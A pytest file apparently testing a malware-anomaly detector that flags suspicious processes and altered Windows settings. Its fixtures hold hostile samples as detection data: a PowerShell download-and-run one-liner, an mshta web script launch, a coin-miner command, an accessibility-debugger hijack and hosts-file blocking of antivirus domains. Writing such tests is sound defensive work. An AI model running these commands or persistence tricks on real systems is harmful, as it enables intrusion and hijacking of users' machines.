"""pcstate.anomalies: what is reported, what is not, and that nothing private is exposed."""

from __future__ import annotations

import pytest

from benchsuite.core.model import Severity
from benchsuite.domains.pcstate.anomalies_logic import (
    Process,
    Weight,
    assess,
    redirected_hosts,
    setting_findings,
    suspects,
)

SYS = "C:\\Windows\\System32\\"


def _p(
    exe: str | None, *, name: str = "", parent: str = "explorer.exe", command: str = "",
    signature: str | None = "Valid", cpu: float | None = 0.0, exists: bool | None = True,
    ports: tuple[int, ...] = (), autostart: bool = False,
) -> Process:  # fmt: skip
    shown = name or (exe or "").rsplit("\\", 1)[-1]
    return Process(
        1, shown, exe, parent, command, cpu, signature, "Somebody", exists, ports, autostart
    )


def _ids(p: Process, windows: bool = True) -> set[str]:
    return {s.id for s in assess(p, windows=windows)}


@pytest.mark.parametrize(
    "p",
    [
        _p(SYS + "svchost.exe"),
        _p("C:\\Windows\\explorer.exe"),
        _p("C:\\Windows\\SysWOW64\\rundll32.exe"),
        _p("C:\\Program Files\\Google\\Chrome\\chrome.exe", ports=(9222,)),
        _p("C:\\Users\\me\\AppData\\Local\\Programs\\code\\Code.exe"),
        _p("C:\\PF\\Ableton\\Live.exe", cpu=90.0),  # signed and busy: pcstate.processes' business
        _p(None, name="Secure System", signature=None, exists=None, cpu=None),
        _p("C:\\PF\\v1.2.exe"),
        _p("C:\\Windows\\System32\\cmd.exe", command="cmd /c npm run -e production"),
    ],
)
def test_ordinary_programs_are_not_reported(p: Process) -> None:
    assert suspects([p], windows=True) == []


@pytest.mark.parametrize(
    ("p", "signal"),
    [
        (_p("C:\\Users\\me\\AppData\\Roaming\\svchost.exe"), "masquerade"),
        (_p("C:\\ProgramData\\taskhostvv.exe"), None),  # two letters away: not judged
        (_p("C:\\ProgramData\\taskhosw.exe"), "lookalike"),
        (_p("C:\\ProgramData\\fontdrvhsot.exe"), "lookalike"),
        (_p("C:\\PF\\app.exe", signature="HashMismatch"), "altered"),
        (_p("C:\\PF\\app.exe", signature="NotTrusted"), "not_trusted"),
        (_p("C:\\Users\\me\\Desktop\\invoice.pdf.exe"), "double_extension"),
        (_p(SYS + "cmd.exe", parent="WINWORD.EXE"), "from_document"),
        (_p("C:\\x\\a.exe", command="a -o stratum+tcp://pool:3333"), "coin_miner"),
        (_p(SYS + "mshta.exe", command="mshta.exe http://x/y.hta"), "script_from_web"),
        (
            _p(SYS + "p.exe", command="IEX (New-Object Net.WebClient).DownloadString('h')"),
            "download_and_run",
        ),
    ],
)
def test_strong_signals_are_a_warning(p: Process, signal: str | None) -> None:
    found = suspects([p], windows=True)
    if signal is None:
        assert found == []
        return
    (suspect,) = found
    assert signal in {s.id for s in suspect.signals}
    assert suspect.severity is Severity.WARNING


def test_weak_facts_alone_are_never_reported() -> None:
    p = _p("C:\\Tools\\mytool.exe", signature="NotSigned", ports=(8080,), autostart=True)
    assert _ids(p) == {"unsigned", "unsigned_listening", "unsigned_autostart"}
    assert all(s.weight is Weight.WEAK for s in assess(p, windows=True))
    assert suspects([p], windows=True) == []


def test_one_medium_signal_is_information_two_are_a_warning() -> None:
    temp = "C:\\Users\\me\\AppData\\Local\\Temp\\x\\setup.exe"
    assert suspects([_p(temp)], windows=True) == []  # signed installer
    (one,) = suspects([_p(temp, signature="NotSigned")], windows=True)
    assert one.severity is Severity.INFO
    (two,) = suspects([_p(temp, signature="NotSigned", cpu=60.0)], windows=True)
    assert two.severity is Severity.WARNING


def test_unknown_signature_is_not_called_unsigned() -> None:
    assert _ids(_p("C:\\PF\\a.exe", signature=None, cpu=90.0)) == set()


def test_command_lines_are_never_shown() -> None:
    secret = "a.exe -o stratum+tcp://pool --password hunter2"
    (found,) = suspects([_p("C:\\x\\a.exe", command=secret)], windows=True)
    assert "hunter2" not in " ".join(str(s.text) for s in found.signals)


def test_linux() -> None:
    assert _ids(_p("/usr/bin/bash", signature=None), windows=False) == set()
    assert _ids(_p("/dev/shm/.x", signature=None), windows=False) == {"hidden", "unusual_folder"}
    gone = _p("/opt/app/app (deleted)", signature=None, exists=False)
    assert _ids(gone, windows=False) == {"file_gone"}


NORMAL = {
    "winlogon": {"shell": "explorer.exe", "userinit": "C:\\windows\\system32\\userinit.exe,"},
    "appinit": {"dlls": "", "enabled": 0},
    "debuggers": None,
    "hosts": ["192.168.1.2 host.docker.internal", "127.0.0.1 kubernetes.docker.internal"],
    "proxy": {"enabled": 0, "server": "old:8080", "auto_config": None},
    "wmi_consumers": [],
    "detections": [],
}


def test_normal_settings_and_unreadable_ones_have_no_findings() -> None:
    assert setting_findings(NORMAL) == []
    assert setting_findings(dict.fromkeys(NORMAL)) == []


@pytest.mark.parametrize(
    ("changed", "expected"),
    [
        ({"winlogon": {"shell": "explorer.exe, bad.exe", "userinit": ""}}, "pcstate.setting_shell"),
        (
            {
                "winlogon": {
                    "shell": "",
                    "userinit": "C:\\Windows\\system32\\userinit.exe,C:\\x.exe",
                }
            },
            "pcstate.setting_userinit",
        ),
        ({"appinit": {"dlls": "C:\\x.dll", "enabled": 1}}, "pcstate.setting_appinit"),
        # PowerShell writes a one-element list as the element itself.
        (
            {"debuggers": {"program": "sethc.exe", "debugger": "cmd.exe"}},
            "pcstate.setting_debugger",
        ),
        ({"hosts": "0.0.0.0 update.microsoft.com"}, "pcstate.setting_hosts"),
        (
            {"wmi_consumers": {"name": "x", "type": "CommandLineEventConsumer"}},
            "pcstate.setting_wmi",
        ),
        ({"proxy": {"enabled": 1, "server": "1.2.3.4:80"}}, "pcstate.setting_proxy"),
        (
            {"detections": {"time": "2026-12-01", "resources": "file:_C:\\x.exe"}},
            "pcstate.antivirus_detections",
        ),
    ],
)
def test_altered_settings(changed: dict[str, object], expected: str) -> None:
    assert [f.id for f in setting_findings({**NORMAL, **changed})] == [expected]


def test_hosts_names_are_compared_by_whole_parts() -> None:
    blocked = ["0.0.0.0 download.eset.com", "0.0.0.0 x.windowsupdate.com", "0.0.0.0 avg.com"]
    ordinary = ["127.0.0.1 reset.myapp.local", "127.0.0.1 notmicrosoft.com", "127.0.0.1 savg.com"]
    assert redirected_hosts(blocked + ordinary) == blocked


def test_hosts_entries_without_a_name_are_ignored() -> None:
    assert redirected_hosts(["127.0.0.1", "", "0.0.0.0 ads.example.com"]) == []
